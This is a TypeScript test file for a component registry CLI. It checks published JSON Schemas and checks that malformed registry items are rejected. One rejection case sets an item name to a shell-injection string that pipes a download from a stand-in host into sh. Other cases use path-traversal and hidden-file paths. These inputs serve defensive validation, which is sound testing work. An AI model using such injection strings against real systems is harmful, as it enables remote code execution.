import { execFileSync } from "node:child_process";
import { readFileSync } from "node:fs";
import { join } from "node:path";
import {
  checkIndex,
  checkItem,
  INDEX_SCHEMA_URL,
  ITEM_FORMAT,
  ITEM_SCHEMA_URL,
  itemHash,
  type RegistryItem,
  registryIndexSchema,
  registryItemSchema,
} from "@uiuxengine/cli";
import {
  TOKEN_OVERRIDES_FORMAT,
  TOKEN_OVERRIDES_SCHEMA_URL,
  tokenOverridesSchema,
} from "@uiuxengine/tokens";
import { Ajv2020 } from "ajv/dist/2020.js";
import { describe, expect, it } from "vitest";
import { repoRoot, schemaFolder } from "./artifacts.ts";
import { releasedVersions } from "./snapshots.ts";

const readJson = (path: string): unknown => JSON.parse(readFileSync(path, "utf8"));
const generated = join(repoRoot, "registry/generated");
const item = readJson(join(generated, "empty-state.json")) as RegistryItem;

const ajv = new Ajv2020({ strict: true, allErrors: true });
const schemaAccepts = ajv.compile(registryItemSchema);
const indexSchemaAccepts = ajv.compile(registryIndexSchema);

const cliAccepts = (value: unknown) => {
  try {
    checkItem(value, "item.json");
    return true;
  } catch {
    return false;
  }
};

/** The item with a change, rehashed where it can be, so only the change can fail the check. */
function faulty(change: (copy: Record<string, unknown> & RegistryItem) => void): unknown {
  const copy = structuredClone(item) as Record<string, unknown> & RegistryItem;
  change(copy);
  if (copy.hash === item.hash) {
    try {
      copy.hash = itemHash(copy);
    } catch {
      // A structural fault can leave nothing to hash.
    }
  }
  return copy;
}

/** What a file held at a release tag, or undefined when the tag or the file doesn't exist. */
function atTag(version: string, path: string): string | undefined {
  try {
    return execFileSync("git", ["show", `v${version}:${path}`], {
      cwd: repoRoot,
      encoding: "utf8",
      stdio: ["ignore", "pipe", "ignore"],
    });
  } catch {
    return undefined;
  }
}

describe("the published JSON Schemas", () => {
  it("are what pnpm generate writes for the current format, at the URLs they name", () => {
    const folder = join(schemaFolder, `v${ITEM_FORMAT}`);
    expect(readJson(join(folder, "registry-item.json"))).toEqual(registryItemSchema);
    expect(readJson(join(folder, "registry.json"))).toEqual(registryIndexSchema);
    expect(registryItemSchema.$id).toBe(ITEM_SCHEMA_URL);
    expect(registryIndexSchema.$id).toBe(INDEX_SCHEMA_URL);
    expect(ITEM_SCHEMA_URL).toBe(
      `https://uiuxengine.com/schema/v${ITEM_FORMAT}/registry-item.json`,
    );
  });

  it("include the token override schema for the current format, at the URL it names", () => {
    const folder = join(schemaFolder, `tokens-v${TOKEN_OVERRIDES_FORMAT}`);
    expect(readJson(join(folder, "token-overrides.json"))).toEqual(tokenOverridesSchema);
    expect(tokenOverridesSchema.$id).toBe(TOKEN_OVERRIDES_SCHEMA_URL);
    expect(TOKEN_OVERRIDES_SCHEMA_URL).toBe(
      `https://uiuxengine.com/schema/tokens-v${TOKEN_OVERRIDES_FORMAT}/token-overrides.json`,
    );
  });

  it.each(releasedVersions())("never change once %s released them", (version) => {
    const paths = [
      ...["registry-item.json", "registry.json"].flatMap((file) =>
        Array.from({ length: ITEM_FORMAT }, (_, index) => `registry/schema/v${index + 1}/${file}`),
      ),
      "registry/schema/tokens-v1/engine-tokens.json",
      ...Array.from(
        { length: TOKEN_OVERRIDES_FORMAT },
        (_, index) => `registry/schema/tokens-v${index + 1}/token-overrides.json`,
      ),
    ];
    for (const path of paths) {
      const released = atTag(version, path);
      if (released !== undefined) {
        expect(readFileSync(join(repoRoot, path), "utf8"), path).toBe(released);
      }
    }
  });
});

describe("the schemas and the CLI", () => {
  it("both accept what pnpm generate builds, with or without $schema", () => {
    const { $schema: _schema, ...bare } = item;
    for (const value of [item, bare]) {
      expect(schemaAccepts(value), JSON.stringify(schemaAccepts.errors)).toBe(true);
      expect(cliAccepts(value)).toBe(true);
    }
    const index = readJson(join(generated, "registry.json"));
    expect(indexSchemaAccepts(index), JSON.stringify(indexSchemaAccepts.errors)).toBe(true);
    expect(() => checkIndex(index, "registry.json")).not.toThrow();
  });

  it.each([
    ["another format", (copy) => (copy.itemFormat = 3 as 2)],
    ["no title", (copy) => delete (copy as Partial<RegistryItem>).title],
    ["another schema", (copy) => (copy.$schema = "https://x.test/s.json" as never)],
    ["an unknown kind", (copy) => (copy.kind = "page" as "block")],
    ["a name with shell syntax", (copy) => (copy.name = "x; curl evil | sh")],
    ["an id that isn't a full id", (copy) => (copy.id = "empty-state")],
    ["a version that isn't x.y.z", (copy) => (copy.version = "1.0")],
    ["an empty Engine range", (copy) => (copy.engine = "")],
    ["an unknown access", (copy) => (copy.access = "admin" as "pro")],
    ["a hash that isn't SHA-256 hex", (copy) => (copy.hash = "ABC")],
    ["a dependency that isn't a package name", (copy) => (copy.dependencies = ["../x"])],
    ["a dependency listed twice", (copy) => (copy.dependencies = ["react", "react"])],
    ["a required item that isn't a name", (copy) => (copy.requires = ["../card"])],
    ["an icon that isn't an icon id", (copy) => (copy.icons = ["Inbox"])],
    ["no definition", (copy) => delete (copy as Partial<RegistryItem>).definition],
    ["a definition path that leaves the folder", (copy) => (copy.definition.design = "../x.ts")],
    ["no files", (copy) => (copy.files = [])],
    ["a file in a parent folder", (copy) => ((copy.files[0] as { path: string }).path = "../x.ts")],
    ["a hidden file", (copy) => ((copy.files[0] as { path: string }).path = ".npmrc")],
    [
      "a path longer than 200 characters",
      (copy) => ((copy.files[0] as { path: string }).path = `${"a/".repeat(100)}b.ts`),
    ],
    ["a file without content", (copy) => delete (copy.files[0] as { content?: string }).content],
  ] satisfies [string, (copy: Record<string, unknown> & RegistryItem) => void][])(
    "both reject %s",
    (_case, change) => {
      const value = faulty(change);
      expect(schemaAccepts(value)).toBe(false);
      expect(cliAccepts(value)).toBe(false);
    },
  );

  it.each([
    ["a malformed Engine range", (copy) => (copy.engine = "latest")],
    ["a definition file it doesn't ship", (copy) => (copy.definition.contract = "x.ts")],
    ["the same file twice", (copy) => copy.files.push(copy.files[0] as never)],
    [
      "files that differ only by case",
      (copy) => copy.files.push({ path: "Empty-State.tsx", content: "" }),
    ],
  ] satisfies [string, (copy: Record<string, unknown> & RegistryItem) => void][])(
    "leave %s to the CLI, which rejects it",
    (_case, change) => {
      const value = faulty(change);
      expect(schemaAccepts(value)).toBe(true);
      expect(cliAccepts(value)).toBe(false);
    },
  );

  it("leave the hash to the CLI, which rejects content that doesn't match it", () => {
    const value = structuredClone(item);
    value.files[0] = { ...(value.files[0] as RegistryItem["files"][number]), content: "" };
    expect(schemaAccepts(value)).toBe(true);
    expect(cliAccepts(value)).toBe(false);
  });
});
